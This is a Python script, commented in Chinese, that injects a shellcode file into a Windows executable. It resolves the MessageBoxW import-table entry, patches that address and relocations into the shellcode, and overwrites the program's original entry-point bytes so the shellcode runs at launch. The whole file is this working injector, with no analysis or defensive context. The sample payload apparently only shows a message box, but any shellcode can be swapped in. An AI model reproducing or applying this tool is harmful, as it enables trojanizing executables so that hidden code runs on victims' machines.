#!/usr/bin/env python3
import pefile
import json
import struct
import os

# --- 配置 ---
TARGET_PE = "abc.exe"
SHELLCODE_FILE = "shellcode-payload.bin"
JSON_FILE = "shellcode_info.json"
OUTPUT_PE = "abcpatched_final.exe"

def find_iat_entry_va(pe, target_dll, target_api):
    """
    在PE文件的IAT中查找指定API条目本身的虚拟地址(VA)。
    """
    print(f"[*] Searching for IAT entry VA of {target_api} in {target_dll}...")
    if not hasattr(pe, 'DIRECTORY_ENTRY_IMPORT'):
        print("[!] Error: Target PE has no import table.")
        return None
    
    for entry in pe.DIRECTORY_ENTRY_IMPORT:
        if entry.dll.decode('utf-8').lower() == target_dll.lower():
            for imp in entry.imports:
                if imp.name and imp.name.decode('utf-8') == target_api:
                    # imp.address 就是 IAT 中该函数条目的 VA
                    print(f"[SUCCESS] Found IAT entry for {target_api} at VA: 0x{imp.address:08X}")
                    return imp.address
    
    print(f"[!] Error: Could not find IAT entry for {target_api}.")
    return None

def main():
    # --- 步骤 1: 加载文件 ---
    try:
        print(f"[*] Loading target PE: {TARGET_PE}")
        pe = pefile.PE(TARGET_PE)
        
        print(f"[*] Loading shellcode: {SHELLCODE_FILE}")
        with open(SHELLCODE_FILE, 'rb') as f:
            shellcode_bytes = f.read()

        print(f"[*] Loading metadata: {JSON_FILE}")
        with open(JSON_FILE, 'r') as f:
            shellcode_info = json.load(f)
    except Exception as e:
        print(f"[!] Failed during file loading: {e}")
        return

    # --- 步骤 2: 找到OEP信息 ---
    original_oep_rva = pe.OPTIONAL_HEADER.AddressOfEntryPoint
    try:
        original_oep_offset = pe.get_offset_from_rva(original_oep_rva)
        print(f"[+] Original Entry Point RVA: 0x{original_oep_rva:X}")
        print(f"[+] Corresponding File Offset: 0x{original_oep_offset:X}")
    except pefile.PEFormatError:
        print(f"[!] Error: Cannot map Entry Point RVA 0x{original_oep_rva:X} to a file offset.")
        pe.close()
        return

    # --- 步骤 3: 修复 Shellcode ---
    print("\n[*] Patching shellcode...")
    
    patched_shellcode = bytearray(shellcode_bytes)

    # 3.1 *** 关键修复 1: 填充 IAT 条目的地址 ***
    # 找到 MessageBoxW 在 IAT 中的条目地址 (指针的地址)
    messagebox_iat_entry_va = find_iat_entry_va(pe, 'user32.dll', 'MessageBoxW')
    if messagebox_iat_entry_va is None:
        print(f"[!] Aborting: Cannot proceed without MessageBoxW IAT entry VA.")
        pe.close()
        return
        
    # 根据 JSON 文件找到 shellcode 中 dword_0 的偏移
    # SC_EXPORT_DATA(mystruct*, myMessageboxa) -> myMessageboxa 是 dword_0
    api_placeholder_offset = shellcode_info['exports']['myMessageboxa']
    
    # 将这个 IAT 条目的 VA 填入 shellcode 的 dword_0 位置
    packed_addr = struct.pack('<L', messagebox_iat_entry_va)
    patched_shellcode[api_placeholder_offset : api_placeholder_offset + 4] = packed_addr
    print(f"    - Patched IAT entry VA (0x{messagebox_iat_entry_va:X}) into shellcode offset {api_placeholder_offset} (dword_0).")

    # 3.2 *** 关键修复 2: 使用正确的基址进行重定位 ***
    # 重定位的基址是整个 shellcode 块的起始运行时地址
    shellcode_runtime_base_va = pe.OPTIONAL_HEADER.ImageBase + original_oep_rva
    print(f"    - Shellcode runtime base VA for relocation is: 0x{shellcode_runtime_base_va:X} (ImageBase + OEP RVA)")
    
    for reloc_offset in shellcode_info['relocations']:
        current_val_bytes = patched_shellcode[reloc_offset : reloc_offset + 4]
        relative_offset = struct.unpack('<L', current_val_bytes)[0]
        
        # 计算最终的绝对地址：基地址 + 相对偏移
        final_addr = shellcode_runtime_base_va + relative_offset
        
        # 将计算出的绝对地址写回shellcode
        patched_shellcode[reloc_offset : reloc_offset + 4] = struct.pack('<L', final_addr)
        print(f"    - Relocated address at shellcode offset {reloc_offset}: original relative offset 0x{relative_offset:X} -> final VA 0x{final_addr:X}")

    # --- 步骤 4: 修改 PE 文件 ---
    print("\n[*] Modifying PE file...")

    # 4.1 修改 PE 头的入口点，使其指向 shellcode 的起始位置
    # --- 主要修改点: 移除了 "+ 4" ---
    new_entry_point_rva = original_oep_rva
    pe.OPTIONAL_HEADER.AddressOfEntryPoint = new_entry_point_rva
    print(f"    - Changed PE EntryPoint to new RVA: 0x{new_entry_point_rva:X}")

    # 4.2 直接覆盖字节
    print(f"    - Overwriting bytes at file offset 0x{original_oep_offset:X} with patched shellcode...")
    pe.set_bytes_at_offset(original_oep_offset, bytes(patched_shellcode))

    # --- 步骤 5: 保存修改后的文件 ---
    try:
        print(f"\n[*] Writing final patched PE to: {OUTPUT_PE}")
        pe.write(OUTPUT_PE)
        print(f"\n[SUCCESS] PE file '{OUTPUT_PE}' patched successfully.")
    except Exception as e:
        print(f"[!] Failed to write output file: {e}")
    finally:
        pe.close()

if __name__ == '__main__':
    main()